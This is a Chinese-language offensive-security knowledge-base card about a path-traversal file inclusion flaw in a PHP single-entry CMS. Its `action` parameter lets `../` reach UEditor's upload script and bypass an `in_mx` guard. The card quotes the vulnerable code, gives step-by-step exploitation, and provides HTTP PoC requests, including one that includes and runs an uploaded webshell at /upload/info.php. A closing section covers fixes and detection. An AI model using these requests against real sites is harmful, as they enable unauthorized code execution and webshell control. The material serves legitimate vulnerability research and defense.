---
id: web-php-file-inclusion-single-entry-action-param-traversal-ueditor
title: 单入口 CMS 的 action 参数未过滤 ../：@include("./inc/lib/".trim($_REQUEST["action"]).".php") 拼接路径，action=../../static/ueditor/ueapi/action_upload 即可包含任意目录的独立脚本，绕开 in_mx 单入口限制
type: scenario
domain: web
path: web/php/file-inclusion
technique: single-entry-cms-action-include-traversal
tags:
- php
- file-inclusion
- lfi
- path-traversal
- single-entry
- cms
- include
- ueditor
- htaccess
- request-param
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1401
  verified_at: '2026-12-20T01:34:28+08:00'
  notes: 已对照原文 global.php/global_page.php 代码、.htaccess 与复现 URL 核对；修正失效 wikilink 为 thinkcmfx 前缀 id；未复现。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-single-entry-action-param-traversal-ueditor/
draft: false
kb_aliases:
- 单入口 action 参数 include 路径穿越
- include ./inc/lib/ action 拼接穿越
- action=../../ 包含 ueditor action_upload
- 绕开 in_mx 单入口常量 包含任意 PHP 文件
- index.html action 参数包含执行已上传 shell
---

## 一句话结论

某单入口 CMS 用常量 `in_mx` 禁止直接访问 `/inc/module/` 下的模块文件，但在 `global_page.php` 里对白名单内的 `$p`（默认 `index`）把 `$_REQUEST["action"]` 原样拼进 `@include("./inc/lib/".trim($_REQUEST["action"]).".php")`；`action` 未做路径过滤，传 `../../static/ueditor/ueapi/action_upload` 即可包含任意相对路径的 `.php` 文件（如本该走独立入口的 UEditor 上传接口 `action_upload.php`），因为 `index.php` 已 `define('in_mx', TRUE)`，被包含文件的 `if (!defined('in_mx')) exit('Access Denied')` 守卫也随之失效——单入口限制被绕开。

## 原理

- **单入口设计**：`index.php` 顶部 `define('in_mx', TRUE)`，随后按 `$_GET['p']` 分发：`$p = isset($_GET['p']) ? addslashes($_GET['p']) : ''; $p = (trim($p)=='') ? 'index' : trim($p);`——`admin` 走 `global_admin.php`、`install` 走 `install/index.php`、其余默认分支在 `strpos($p,"n-")===0 || $ym_url_path[0]==='news'` 时走 `global_news.php`，否则 `include("./inc/function/global_page.php")`。其它文件都带 `if (!defined('in_mx')) {exit('Access Denied');}` 防直接访问。
- **global_page.php 的 include 拼接**：
  ```php
  $ym_module = array('index','cart','user','apidata');
  if(in_array($p, $ym_module)) {
      if(trim($_REQUEST["action"])!=''){
          @include("./inc/lib/".trim($_REQUEST["action"]).Ext); exit();
      }
      require("./inc/module/".$p.Ext);
      @include template($p, $ym_tpl."/"); exit();
  }
  ```
  常量 `Ext` 为 `php`。代码本意是加载 `inc/lib/` 下的库函数，但 `action` 取自 `$_REQUEST`（GET/POST/Cookie 均可），直接拼路径，没有任何 `../` 过滤、`basename` 或目录白名单。
- **穿越原语**：不传 `p` 时默认 `index`（在 `$ym_module` 白名单内），`action=../../static/ueditor/ueapi/action_upload` → 实际包含 `./inc/lib/../../static/ueditor/ueapi/action_upload.php`。因为 include 发生在 `index.php` 作用域内，`in_mx` 已定义，目标文件的 `Access Denied` 检查通过并执行其逻辑——相当于把这些“只应内部访问”的独立脚本拉进单入口上下文（原文指出：UEditor 的 `action_upload.php` 默认不能直接访问，但可经该 include 间接访问）。
- **为何过滤没拦住**：`global.php` 先对 GPC 跑 `StopAttack`（SQLi/XSS 黑名单正则：`\b(and|or)\b...`、`<\s*script\b`、`UNION.+?SELECT`、`(SELECT|DELETE).+?FROM` 等，`urldecode` 后 `preg_match`，命中打印“网址有误~”并 exit），该黑名单没有对 `action` 做路径白名单；随后 `foreach($_GET as $key=>$value) $$key = addslashes_yec($value);`（POST 同）只是 `addslashes`，只转义引号/反斜杠/NUL，不影响 `.` 与 `/`。原文据此判定“可控参数 action 没有过滤，可以通过 `../` 回溯到其他目录”并在复现中打通。
- **注意（复现核对点）**：文中摘录的黑名单里有一段回溯匹配分支源码写作 `\/\.+?\\/`，按 PHP 双引号字符串处理后在正则中为 `\/\.+?\/`（匹配“被斜杠包裹的点段”如 `/../`），理论上能匹配 `../../` 中的 `/../`——但原文 PoC 的 `../../static/...` 请求未被拦截；若照搬该过滤代码复现被拦，应以目标实际过滤行为为准（例如减少层数、换入口路径相对位置）。
- **.htaccess 下的二次利用**：系统自带 `.htaccess`：`RewriteEngine On; RewriteBase /; RewriteRule ^(.*)\.html$ /index.php?p=$1&%{QUERY_STRING} [L]`。开启 mod_rewrite（或 nginx 引入 `.htaccess`）时 `.html` 请求被改写到 `index.php?p=...`，上传目录里生成的 shell 不能直接访问；此时用 `index.html?action=../../upload/info` 把已上传的 `info.php` 包含执行即可（直接请求 `index.php?action=...` 也走同一路径，`p` 默认 `index`）。
- **边界**：需 `p` 落在 `$ym_module` 白名单（不传 `p` 即满足）、`action` 非空且入口未做字符白名单、`Ext` 固定 `.php`（只能包含 PHP 文件，不能读普通文本）、`open_basedir` 不限制越界、目标相对路径文件存在。若入口改为 `basename()`/`realpath()` 白名单校验或不使用 `$_REQUEST`，即失效。

## 触发条件

- 目标为采用 `in_mx` 单入口架构的该电商 CMS（`p` 默认 `index` 走 `global_page.php`）。
- `action` 参数可控且未被过滤 `../`（`StopAttack` 黑名单不命中即可通过 `$_REQUEST` 进入）。
- 被包含目标为相对 `./inc/lib/` 可达的 `.php` 文件。
- 若已上传 shell 且 `.htaccess` 使上传目录不能直接执行，则用本原语包含执行。

## 利用步骤

1. 确认入口：请求 `/index.php`（或 `/index.html`，由 rewrite 映射为 `p=index`）进入 `global_page.php` 默认分支。
2. 验证 include 穿越：`GET /index.php?action=../../static/ueditor/ueapi/action_upload`（`p` 默认 `index`）——该文件在 `in_mx` 已定义下被执行；`./inc/lib/../../static/ueditor/ueapi/action_upload.php` 即目标。
3. 结合 UEditor 上传点上传 PHP shell（见关联卡：借 `$$key` 参数注册覆盖未初始化的 `$CONFIG`），文件落盘 `/upload/info.php`。
4. 若 rewrite 开启导致 shell 不能直接访问，`GET /index.html?action=../../upload/info` 包含执行 shell 并连接。
5. 清理并记录。

## PoC

```http
# 1) 包含任意目录的独立 PHP 脚本（此处为 UEditor 上传接口，p 默认 index）
GET /index.php?action=../../static/ueditor/ueapi/action_upload HTTP/1.1
Host: <target>

# 2) 与 index.html 等价（.htaccess 将 *.html 重写到 index.php?p=...）
GET /index.html?action=../../static/ueditor/ueapi/action_upload HTTP/1.1
Host: <target>
```

```http
# 3) shell 落盘 /upload/info.php 后，绕过 .htaccess 直接访问限制包含执行
GET /index.html?action=../../upload/info HTTP/1.1
Host: <target>
```

```text
# 路径解析：./inc/lib/ + ../../static/ueditor/ueapi/action_upload + .php
#         = ./static/ueditor/ueapi/action_upload.php
# ./inc/lib/ + ../../upload/info + .php = ./upload/info.php
```

## 变体与关联

- **同机制单入口 include 穿越**：[[web-php-file-inclusion-xhcms-single-entry-r-param-traversal]]（xhcms 单入口 `?r=` 拼 `files/`，addslashes 不拦 `../`）、[[web-php-file-inclusion-xhcms-index-r-param-path-truncation]]；本卡差异在于参数来自 `$_REQUEST['action']`，且目标是逃出 `inc/lib/` 后把“其它入口的脚本”拉进已定义 `in_mx` 的上下文。
- **本链第二步（配置覆盖上传）**：[[web-generic-file-upload-ueditor-action-upload-config-variable-register-overwrite]]（被 include 的 `action_upload.php` 未加载 config.json → `$$key` 注册 `$CONFIG` → `fileAllowFiles` 加 `.php`）。
- **UEditor 上传配置/路径覆盖同族**：[[web-generic-file-upload-mcms-ueditor-jsonconfig-allowfiles-jspx-rce]]、[[web-generic-file-upload-ueditor-filepathformat-traversal]]、[[web-generic-file-upload-ueditor-default-whitelist-xml-xss]]、[[web-generic-file-upload-thinkcmfx-ueditor-uploadsetting-null-exts-checkext-bypass]]。
- **PHP 变量注册/覆盖同族**：[[web-php-dcr-cms-variable-register-unlink-dir-arbitrary-delete]]、[[web-generic-auth-duomicms-variable-override-session-forge]]、[[web-php-seacms-variable-override-session-admin-hashstr-getshell]]。
- **变体**：把 `p` 设为 `cart`/`user`/`apidata` 同样进入 include 分支；`$_REQUEST` 可用 POST/Cookie 传 `action`（`p!=admin` 时 POST 也会被 `StopAttack` 过一遍）；`Ext` 固定 `.php` 故不能直接读文本，但可包含 `inc/lib` 之外的任意可执行脚本。

## 检测与防御

- **修 include**：`action` 必须做严格白名单映射（如 `'index' => 'index.php'`）或 `realpath()` 校验结果仍在 `inc/lib/` 内并用 `basename()` 过滤 `../`；不接受 `$_REQUEST` 中的路径片段。
- **修单入口守卫**：仅靠 `defined('in_mx')` 无法区分“正常引入”与“被 action 引入”；敏感独立脚本（如 UEditor 上传接口）应改为函数/路由白名单调度，并校验 `realpath(__FILE__)` 或调用上下文；上传接口自身也不得信任未初始化的全局配置变量。
- **检测**：WAF/日志关注 `action=` 中出现 `../`、`%2e%2e`、`%2f` 并指向 `static/`、`upload/` 的包含请求，以及 `index.php?p=index`/`index.html` 后紧跟 `action=` 的调用；对 `$_REQUEST['action']` 记录告警。
- **响应**：下线暴露的 UEditor 旧接口、打补丁，排查 upload 目录可疑 `.php` 并审计 webshell。
